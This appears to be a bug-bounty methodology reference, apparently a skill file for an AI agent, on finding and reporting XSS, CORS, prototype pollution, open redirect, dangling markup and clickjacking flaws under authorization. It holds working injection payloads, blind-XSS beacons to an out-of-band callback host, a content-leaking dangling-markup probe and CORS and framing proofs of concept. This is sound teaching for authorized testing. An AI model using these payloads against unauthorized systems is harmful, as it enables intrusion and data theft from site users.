# XSS & Client-Side

Cross-site scripting and the wider family of client-side bugs (prototype pollution, `postMessage`
abuse, open redirect, dangling markup, reverse tabnabbing, CORS, clickjacking) are where an attacker
gets code, data, or trust *in the victim's browser*. They are among the most common paid findings in
bug-bounty programs because scanners miss context and because modern single-page apps push huge
amounts of logic into JavaScript. This reference is a **methodology** for finding, safely confirming,
and reporting these flaws against a target you are **authorized** to test.

> **Authorization first.** Everything here assumes the target URL is in an active bug-bounty / VDP
> scope, in a signed pentest engagement, or is an asset you own. Client-side testing runs code in a
> browser and can, done carelessly, touch real users. See
> `references/01-authorization-and-scope.md` before you send a single payload. If an endpoint or a
> third-party origin (widget host, CDN, analytics) is not explicitly in scope, treat it as out of
> scope until proven otherwise.

---

## Scope, rules of engagement, and safety

XSS and client-side testing is unusual in that a *successful* proof can execute against whoever loads
the page. That makes discipline non-negotiable.

- **Prove it on yourself.** The canonical non-destructive proof of script execution is a benign
  marker that only *you* observe: `alert(document.domain)`, `console.log`, `prompt()`, or a DNS/HTTP
  callback to *your own* Burp Collaborator / interactsh instance. Never plant a payload that fires in
  other users' sessions (a stored payload with `alert(1)` on a shared page can hit real customers).
- **Prefer `document.domain` over `alert(1)`.** `alert(document.domain)` in a screenshot proves *which
  origin* executed the script — far stronger evidence, and it distinguishes the real origin from a
  sandboxed iframe or a `null`-origin frame.
- **Minimal PoC.** Demonstrate execution, then stop. You do not need to steal a cookie, pivot to
  account takeover, or run a keylogger to prove impact — describe the impact in the report and, if the
  program wants confirmation, use *your own* second test account.
- **Never exfiltrate or retain real user data.** If a payload could read another user's data (stored
  XSS on an admin panel, a CORS leak), stop at the point where you have shown the *capability*.
  Capture the response, redact anything belonging to a real user, and delete it after the report is
  accepted.
- **Rate limits and ROE.** DOM/XSS fuzzing generates many requests. Respect the program's request-rate
  cap, throttle Intruder/Scanner, and avoid volumetric behaviour. Blind-XSS beacons must point only
  at infrastructure you control and stay within scope.
- **No destructive payloads.** Where a payload could delete/modify data or degrade the service (e.g. a
  DOM-clobbering payload that overwrites app state, a `while(1)` loop), show only the safe
  confirmation form.

---

## OWASP mapping and terminology

| Class | OWASP Top 10 (2021) | OWASP API (2023) | WSTG |
|---|---|---|---|
| Reflected / Stored / DOM XSS | A03: Injection | — | WSTG-CLNT-01/02, WSTG-INPV-01 |
| CSP weaknesses | A05: Security Misconfiguration | — | WSTG-CLNT-12 |
| Prototype pollution | A03 / A08 | — | WSTG-CLNT (2024+) |
| `postMessage` / web messaging | A03 / A04 | — | WSTG-CLNT-11 |
| Open redirect | A01 / A10 (SSRF-adjacent) | — | WSTG-CLNT-04 |
| CORS misconfiguration | A05 | API8:2023 Sec. Misconfig | WSTG-CLNT-07 |
| Clickjacking | A05 | — | WSTG-CLNT-09 |
| Reverse tabnabbing / dangling markup | A03 / A05 | — | WSTG-CLNT-04/13 |

Terminology note (2024/2025): PortSwigger and OWASP now treat **DOM-based** vulnerabilities as a
first-class category with dedicated *sources* (where attacker input enters JS) and *sinks* (dangerous
functions that act on it). Learn the source/sink model — it underpins DOM XSS, DOM open redirect,
DOM prototype pollution, and web-message bugs alike.

Primary references:
- PortSwigger Web Security Academy — XSS: <https://portswigger.net/web-security/cross-site-scripting>
- PortSwigger XSS cheat sheet: <https://portswigger.net/web-security/cross-site-scripting/cheat-sheet>
- OWASP XSS Prevention Cheat Sheet: <https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html>
- OWASP DOM-based XSS Prevention: <https://cheatsheetseries.owasp.org/cheatsheets/DOM_based_XSS_Prevention_Cheat_Sheet.html>

---

## Overall approach to the target

Given a single target URL, work outward in this order. Map first, then probe, then confirm.

1. **Proxy everything.** Route the browser through Burp so every request/response, redirect, and
   background XHR/fetch is captured. See `.claude/skills/burp-suite/references/02-proxy-and-target.md`.
2. **Crawl and inventory sinks.** Walk the app as a real user (login, registration, profile, search,
   comments, file names, error pages). In Burp's **Target > Site map**, note every reflection point,
   every place your input renders back into HTML/JS, and every `redirect`/`returnUrl`/`next`
   parameter.
3. **Classify each input by context.** For every reflection, ask: does my input land in HTML text, an
   HTML attribute, a `<script>` block, a URL/`href`, a CSS context, or a JS string? Context decides
   the payload (see the context table below).
4. **Turn on DOM Invader** for the whole session to surface DOM XSS, prototype pollution, and
   web-message issues automatically as you browse. See
   `.claude/skills/burp-suite/references/08-tools-and-utilities.md` (DOM Invader).
5. **Run a scan on in-scope hosts.** Burp Scanner (Pro) is strong at reflected/stored/DOM XSS and CORS.
   Use it to widen coverage, then confirm every finding by hand. See
   `.claude/skills/burp-suite/references/04-scanner-and-dast.md`.
6. **Confirm with the safe PoC**, screenshot `alert(document.domain)` or the Collaborator hit, and
   write the report.

### Burp Suite mapping (quick reference)

| Task | Burp tool | Skill file |
|---|---|---|
| Capture traffic, define scope | Proxy + Target | `.claude/skills/burp-suite/references/02-proxy-and-target.md` |
| Manual payload iteration | Repeater | `.claude/skills/burp-suite/references/03-repeater-and-intruder.md` |
| Fuzz reflections / parameters | Intruder | `.claude/skills/burp-suite/references/03-repeater-and-intruder.md` |
| Automated XSS/CORS discovery | Scanner (DAST) | `.claude/skills/burp-suite/references/04-scanner-and-dast.md` |
| DOM XSS / prototype pollution / postMessage | DOM Invader | `.claude/skills/burp-suite/references/08-tools-and-utilities.md` |
| Blind XSS / OOB callback | Collaborator | `.claude/skills/burp-suite/references/08-tools-and-utilities.md` |
| Clickjacking PoC | Clickbandit | `.claude/skills/burp-suite/references/08-tools-and-utilities.md` |
| CORS / CSRF context | — | `.claude/skills/burp-suite/references/05-auth-and-session-testing.md` |
| Encoding payloads | Decoder | `.claude/skills/burp-suite/references/08-tools-and-utilities.md` |

---

## Reflected XSS

Input in the request is echoed *unsanitized* into the immediate response.

### Where to look

- Search parameters (`?q=`, `?s=`), error messages that echo input, `Referer`-driven content,
  filenames, HTTP headers reflected into the page (`User-Agent`, `X-Forwarded-Host`), and 404/error
  pages.
- Any parameter whose value you can *see* verbatim in the response body.

### Step-by-step confirmation (safe)

1. Send a unique, harmless canary string first — no metacharacters — e.g. `xsprobe9137`.
2. Find every place it lands in the response and note the **context** of each.
3. Add the *minimal* set of metacharacters needed to break out of that context and inject an
   attribute/tag/handler.
4. Confirm with a benign payload:

```
# Reflected in HTML body context — inject a self-firing element (no user harm):
GET /search?q=<img src=x onerror=alert(document.domain)> HTTP/1.1
Host: TARGET
```

5. In Burp Repeater, iterate the payload until the response shows it *unencoded* in an executable
   position, then load the same URL in a proxied browser to see the alert fire. Screenshot it.

> Reflected XSS is delivered via a crafted link, so a real attack needs a victim to click. Your PoC is
> the URL plus the screenshot of `alert(document.domain)` in your own browser. Do **not** distribute
> the link to anyone.

---

## Stored XSS

Input is saved server-side and rendered later to you or to other users.

### Where to look

- Profile fields (display name, bio, avatar URL), comments, reviews, support tickets, filenames on
  upload, address/company fields, and anything an **admin** views (log viewers, user-management
  panels — a classic high-impact stored XSS that fires in an admin session).

### Step-by-step confirmation (safe)

1. Submit a canary in each field, then view every page that renders it (yours and, where the program
   allows, a *second account you control*).
2. Escalate the canary to a context-appropriate payload **only on your own account's data**, so the
   script fires in *your* session, not a real user's:

```
# Stored in a profile "bio" rendered as HTML on your OWN profile page:
POST /account/profile HTTP/1.1
Host: TARGET
Content-Type: application/x-www-form-urlencoded

bio=<img src=x onerror=alert(document.domain)>
```

3. If the field is only viewed by *other* users (e.g. an admin log), do **not** plant a firing
   payload on shared/admin views. Instead prove execution on a view you control, and for the
   cross-user impact use **blind XSS with your own OOB callback** (below) so nothing executes visibly
   in a real user's browser beyond a benign beacon to your infrastructure.
4. Screenshot the alert, then **remove the payload** from the stored field so it cannot affect anyone
   later.

---

## DOM-based XSS

The vulnerability is entirely in client-side JavaScript: a **source** (attacker-controllable input)
flows to a dangerous **sink** without safe encoding. The server may never see the payload (e.g. it
lives in the URL fragment `#`).

### Common sources and sinks

| Sources | Sinks |
|---|---|
| `location`, `location.hash`, `location.search`, `document.URL`, `document.referrer` | `element.innerHTML`, `outerHTML`, `insertAdjacentHTML` |
| `window.name`, `postMessage` data | `document.write`, `document.writeln` |
| `localStorage`, `sessionStorage`, cookies | `eval`, `Function`, `setTimeout`/`setInterval` (string form) |
| URL query/hash parsed in JS | `element.src`/`href` (`javascript:`), jQuery `$()`, `$.html()` |

### Step-by-step confirmation (safe)

1. **Let DOM Invader do the heavy lifting.** Enable it, browse the app, and inject its canary; it
   traces sources to sinks and, where exploitable, auto-generates a working payload. See
   `.claude/skills/burp-suite/references/08-tools-and-utilities.md` (DOM Invader — DOM XSS hunting).
2. **Manual confirmation** where a fragment-based sink is suspected:

```
# If the app reads location.hash and writes it to innerHTML:
https://TARGET/page#<img src=x onerror=alert(document.domain)>
```

3. Set a DevTools breakpoint on the sink (e.g. `innerHTML`) to prove the data path, or use the source
   in the simplest safe form the sink allows (a `javascript:` URL for an `href` sink, an event handler
   for an HTML sink).
4. Because DOM XSS often needs no server round-trip, always test with the browser + DevTools open, not
   just Repeater.

Academy labs: <https://portswigger.net/web-security/cross-site-scripting/dom-based>

---

## Context-aware payloads

The single most important XSS skill is matching the payload to the **rendering context**. Start from
your canary's landing spot and choose the minimal break-out.

| Context | Example landing | Minimal safe break-out |
|---|---|---|
| HTML text/body | `<div>INPUT</div>` | `<img src=x onerror=alert(document.domain)>` |
| HTML tag attribute (quoted) | `<input value="INPUT">` | `"><img src=x onerror=alert(document.domain)>` |
| HTML attribute (unquoted) | `<input value=INPUT>` | ` onmouseover=alert(document.domain) x=` |
| Existing event handler / JS string | `onclick="f('INPUT')"` | `');alert(document.domain)//` |
| `<script>` block | `var a='INPUT';` | `';alert(document.domain);//` |
| URL / `href` sink | `<a href="INPUT">` | `javascript:alert(document.domain)` |
| CSS / style context | `style="width:INPUT"` | context-dependent; usually low-impact, confirm with `expression`-free vectors |
| JSON reflected into script | `{"x":"INPUT"}` | `</script><img src=x onerror=alert(document.domain)>` (if script type mis-set) |

Tips:
- **Filter mapping first.** Before crafting the final payload, probe which characters survive (`<`, `>`,
  `"`, `'`, `` ` ``, `/`, `=`, `(`, `)`). Use Intruder with a character set to see what is
  encoded/stripped, then build around it.
- **Encoding.** Use Burp **Decoder** to build HTML-entity, URL, unicode, or base64 variants when a
  filter blocks the raw form. See `.claude/skills/burp-suite/references/08-tools-and-utilities.md`.
- **Framework contexts.** Angular (`{{constructor.constructor('alert(1)')()}}` in sandbox-escape
  labs), AngularJS legacy, and mustache/handlebars templates have their own vectors — identify the
  framework from responses first.
- **Polyglots** are useful for wide coverage in a single Intruder payload, but for the *report* always
  reduce to the minimal payload for the confirmed context.

Reference: <https://portswigger.net/web-security/cross-site-scripting/contexts>

---

## Blind XSS via out-of-band callback (authorized)

Blind XSS fires somewhere you cannot see — an admin dashboard, a log viewer, a back-office ticketing
tool. Confirm it with a benign beacon to infrastructure **you control**.

### Method

1. Use **Burp Collaborator** (Pro) or a self-hosted interactsh/OAST server as the callback. See
   `.claude/skills/burp-suite/references/08-tools-and-utilities.md` (Collaborator).
2. Inject a payload that only *phones home* — no data theft, no destructive action — into fields that
   feed internal tools (name, user-agent on account creation, support-ticket body):

```
# Benign beacon only — proves execution + shows which internal page rendered it.
"><script src="https://YOUR-ID.oastify.com/x.js"></script>
```

or a fetch beacon that carries only the executing origin (no user data):

```
<img src=x onerror="new Image().src='https://YOUR-ID.oastify.com/?d='+encodeURIComponent(location.host)">
```

3. When Collaborator records the DNS/HTTP hit, you have proof of execution in the hidden context. Note
   the referring page if present.
4. **Do not** beacon cookies, tokens, or other users' data. The origin/host is sufficient proof; the
   report describes the theoretical impact. Purpose-built blind-XSS platforms exist, but keep the
   payload to a benign beacon and the callback host in scope/owned by you.

---

## CSP review and common bypass classes

A Content-Security-Policy can turn a would-be XSS into a non-issue — or a weak CSP can give a false
sense of safety. Review the policy whenever you find (or suspect) an injection.

### How to review

1. Capture the `Content-Security-Policy` response header (or `<meta http-equiv>`). Paste it into
   **Google CSP Evaluator** (<https://csp-evaluator.withgoogle.com/>) for a quick weakness read.
2. Check for the classic weaknesses below.

| Weakness | Why it matters | What to check |
|---|---|---|
| `unsafe-inline` in `script-src` | Inline handlers/scripts execute → CSP gives no XSS protection | Look for `'unsafe-inline'` with no nonce/hash |
| `unsafe-eval` | `eval`/`Function` sinks become exploitable | Present in `script-src` |
| Overly broad host allowlist | Attacker-controlled file on an allowed CDN/origin runs | `*`, `https:`, broad `*.cdn.com` |
| JSONP / Angular on an allowed host | Known gadget endpoints bypass the policy | Allowlisted domains hosting JSONP callbacks or old AngularJS |
| Missing `object-src`/`base-uri` | `<base>` hijack or plugin content | No `object-src 'none'`, no `base-uri` |
| Nonce reuse / predictable nonce | Reused nonce lets injected script declare it | Same nonce across responses |
| `strict-dynamic` misuse | A trusted script that loads attacker input propagates trust | Present with a vulnerable loader |
| Reportedly enforced but `report-only` | No actual blocking | `Content-Security-Policy-Report-Only` only |

3. If you have an injection point but CSP blocks the obvious payload, look for an **allowlisted gadget**
   (a script on an allowed origin you can influence) rather than concluding it's unexploitable.
4. Report a weak CSP as a *defense-in-depth* finding on its own where the program accepts it, and as an
   *amplifier* alongside any confirmed injection.

References: PortSwigger CSP — <https://portswigger.net/web-security/cross-site-scripting/content-security-policy>;
OWASP CSP Cheat Sheet — <https://cheatsheetseries.owasp.org/cheatsheets/Content_Security_Policy_Cheat_Sheet.html>

---

## DOM prototype pollution

Attacker input reaches `Object.prototype`, injecting properties that other code later trusts —
sometimes escalating to DOM XSS via a **gadget**.

### Method

1. **DOM Invader has a dedicated prototype-pollution mode** — enable it and browse; it tests
   source-to-`Object.prototype` flows and then scans for gadgets that turn pollution into XSS. See
   `.claude/skills/burp-suite/references/08-tools-and-utilities.md` (prototype pollution hunting).
2. Manual probe via the URL, then check the console for the polluted property:

```
# Add to the URL, then in DevTools console check: Object.prototype.polluted
https://TARGET/?__proto__[polluted]=yes
https://TARGET/?constructor[prototype][polluted]=yes
```

```
// Confirmation in console (read-only, non-destructive):
Object.prototype.polluted   // -> "yes" means the app merged attacker keys into the prototype
```

3. If a gadget exists (e.g. a library reading `config.transport_url` or `innerHTML` from a polluted
   key), DOM Invader will chain it to an `alert`. Keep the PoC to the benign `alert(document.domain)`
   form; do not pollute properties that would corrupt shared app state destructively.

Reference: <https://portswigger.net/web-security/prototype-pollution>

---

## postMessage / web messaging

Cross-origin `postMessage` handlers that don't validate `event.origin` (or that pass `event.data` to a
sink) are a common DOM-XSS and data-leak vector.

### Method

1. **Find the handlers.** DOM Invader logs `postMessage` receivers and shows whether data reaches a
   sink; grep the JS for `addEventListener("message"` and `onmessage`.
2. Check two things per handler: **is `event.origin` validated?** and **does `event.data` flow to a
   sink** (`innerHTML`, `eval`, navigation)?
3. Confirm safely by sending a message from your own attacker page / DevTools:

```
// Run in DevTools console on an attacker-controlled test page that framed the target,
// or against your own local harness. Benign marker only.
targetWindow.postMessage("<img src=x onerror=alert(document.domain)>", "*");
```

4. If the handler writes `event.data` to `innerHTML` with no origin check, the alert fires — proof of
   a web-message DOM XSS. Report the missing origin validation and the sink.

Reference: <https://portswigger.net/web-security/dom-based/controlling-the-web-message-source>

---

## Open redirect

The app redirects to a URL derived from user input (`?next=`, `?returnUrl=`, `?redirect=`,
`?url=`, `?dest=`), letting an attacker send victims to an external site (phishing, or an OAuth
token-leak pivot).

### Method

1. Inventory every redirect parameter (login `next`, logout, OAuth `redirect_uri`, marketing links).
2. Test whether an *external* absolute URL is honoured, using a domain you control:

```
GET /login?next=https://YOUR-CONTROLLED-DOMAIN.example/ HTTP/1.1
Host: TARGET
# Confirm the response 30x Location: (or JS/meta redirect) points off-site.
```

3. If absolute external URLs are blocked, test common filter bypasses safely (still pointing only at a
   domain you own): `//your-domain.example`, `https:/your-domain.example`, `https://target.com@your-domain.example`,
   backslash and whitespace tricks, and `%2f%2f` encodings. Confirm via the `Location` header — no
   need to actually forward a victim.
4. For **OAuth**, a lax `redirect_uri` that allows an attacker origin can leak `code`/`token` — a
   high-severity finding. Confirm the redirect target only; do not capture a real user's token.

Reference: <https://portswigger.net/web-security/dom-based/open-redirection>

---

## Dangling markup injection

When full XSS is blocked (e.g. by CSP) but you can inject *some* HTML, dangling-markup can still
capture page content by leaving an unterminated attribute that swallows following markup into a
request to your server.

### Method (confirmation only)

1. Identify an HTML-context injection where tags/attributes are allowed but script is blocked.
2. Use a **safe, minimal** probe that resolves to *your own* Collaborator host, capturing only enough
   to prove the technique — never a real user's secret:

```
# Non-destructive confirmation: an image whose URL is left "dangling" so the browser
# sends following markup to YOUR collaborator. Use on your own test data only.
<img src="https://YOUR-ID.oastify.com/?leak=
```

3. A Collaborator hit containing your own injected marker proves the sink; stop there. Do **not** run
   this against pages containing real users' secrets, and remove the payload afterward.

Reference: <https://portswigger.net/web-security/cross-site-scripting/dangling-markup>

---

## Reverse tabnabbing

A link with `target="_blank"` but **without** `rel="noopener"` lets the opened page control the
opener via `window.opener.location`, enabling stealth phishing.

### Method

1. Find user-influenced links that open in a new tab (comments, profile "website" fields, share links).
2. Check the rendered `<a>` for `rel="noopener"` / `rel="noreferrer"`. Modern browsers default
   `noopener` for `target="_blank"`, so this is now mostly relevant on older behaviours or when the
   navigation is done in JS (`window.open`).
3. Confirm non-destructively with a page you control that merely rewrites its *own* location or logs
   that `window.opener` is non-null — do not redirect real users:

```html
<!-- On YOUR test page opened by the target's link; benign proof only -->
<script>
  if (window.opener) { console.log("opener reachable — reverse tabnabbing possible"); }
</script>
```

4. Report the missing `rel="noopener"` with the console proof.

---

## CORS misconfiguration testing

A Cross-Origin Resource Sharing policy that reflects the request `Origin` **and** allows credentials
lets a malicious site read authenticated responses. This is the highest-impact CORS bug.

### Method

1. Pick an **authenticated** endpoint that returns sensitive data (e.g. `/api/account`).
2. In Repeater, add an arbitrary `Origin` and inspect the CORS response headers:

```
GET /api/account HTTP/1.1
Host: TARGET
Origin: https://evil.example
Cookie: <your own session>
```

Look at the response:

```
Access-Control-Allow-Origin: https://evil.example      <-- reflects arbitrary origin
Access-Control-Allow-Credentials: true                 <-- AND allows credentials
```

3. The dangerous combination is **`Access-Control-Allow-Origin` reflecting your arbitrary origin
   together with `Access-Control-Allow-Credentials: true`** — that lets `evil.example` read the
   authenticated JSON with the victim's cookies. Confirm both headers are present.
4. Test weaker variants and note their impact:
   - `Access-Control-Allow-Origin: null` + credentials → exploitable from a sandboxed iframe.
   - Subdomain/suffix matching bugs (`target.com.evil.com`, `eviltarget.com`) that pass a lax regex.
   - `*` wildcard — cannot be combined with credentials by spec, so lower impact (no cookies), but
     still a finding if the data is sensitive without auth.
5. **Non-destructive PoC:** demonstrate the header reflection in Repeater and, if the program wants a
   browser PoC, host a small fetch on *your own* page using *your own* second test account's session —
   never a real user's:

```html
<!-- Runs on attacker origin; reads YOUR OWN test account's data as proof of concept -->
<script>
  fetch("https://TARGET/api/account", { credentials: "include" })
    .then(r => r.text())
    .then(d => console.log("CORS read OK, length:", d.length)); // log length only, not the data
</script>
```

6. Keep the proof to *your own* account and log only non-sensitive metadata (length, a field name).
   See CORS context in `.claude/skills/burp-suite/references/05-auth-and-session-testing.md`
   (CORS Misconfiguration) and cross-reference the CSRF material there for state-changing variants.

Reference: <https://portswigger.net/web-security/cors>

---

## Clickjacking

If a sensitive page can be framed, an attacker can overlay it under a decoy so a victim clicks a
hidden action (change email, confirm a transfer, delete account).

### Method

1. Check for framing defenses on sensitive pages:
   - Response header `X-Frame-Options: DENY` / `SAMEORIGIN`, **or**
   - CSP `frame-ancestors 'self'` / `frame-ancestors 'none'`.
2. If **neither** is present, the page is likely framable. Confirm with Burp's **Clickbandit** PoC
   generator, which records a real click sequence and produces a self-contained HTML PoC. See
   `.claude/skills/burp-suite/references/08-tools-and-utilities.md` (Clickbandit).
3. Or confirm with a minimal manual frame in a local file (benign — you click your own frame):

```html
<!DOCTYPE html>
<html>
  <body>
    <h3>decoy</h3>
    <iframe src="https://TARGET/account/settings" width="800" height="600"
            style="opacity:0.3"></iframe>
  </body>
</html>
```

4. If the target renders inside the iframe (rather than breaking out or refusing), it is vulnerable.
   Report which sensitive action can be framed and the missing header/CSP directive.
5. **Severity depends on the action.** A framable static page is low/informational; a framable
   state-changing action (especially one without a CSRF token or SameSite protection) is meaningful.
   Do the PoC against your own account's settings only.

Reference: <https://portswigger.net/web-security/clickjacking>

---

## Non-destructive PoC and reporting checklist

The proof, not the payload, is what gets paid. Keep it minimal, keep it yours.

- **Execution proof:** a screenshot of `alert(document.domain)` (or `prompt`/`console.log`) in a
  proxied browser, showing the URL bar and the origin. For blind/hidden contexts, a Collaborator
  DNS/HTTP log entry tied to your unique ID.
- **Exact reproduction:** the full request (from Repeater), the parameter, the context, and the
  minimal payload for that context — not a polyglot.
- **Scope of impact:** who could be hit, whether interaction is required (reflected vs stored), and
  any amplifiers (weak/absent CSP, no `HttpOnly`, no SameSite).
- **No real user data:** confirm you used only your own accounts and that any beacon pointed only at
  infrastructure you control. State this in the report.
- **Clean up:** remove stored payloads and delete any captured data once the report is accepted.
- **Cross-references:** DOM Invader, Collaborator, Clickbandit and Decoder usage —
  `.claude/skills/burp-suite/references/08-tools-and-utilities.md`; CORS/CSRF context —
  `.claude/skills/burp-suite/references/05-auth-and-session-testing.md`; automated discovery —
  `.claude/skills/burp-suite/references/04-scanner-and-dast.md`; authorization boundaries —
  `references/01-authorization-and-scope.md`.

Report-writing help: <https://portswigger.net/web-security/all-labs> (practice), and each program's
own submission template and severity rubric (often CVSS v3.1/v4.0).
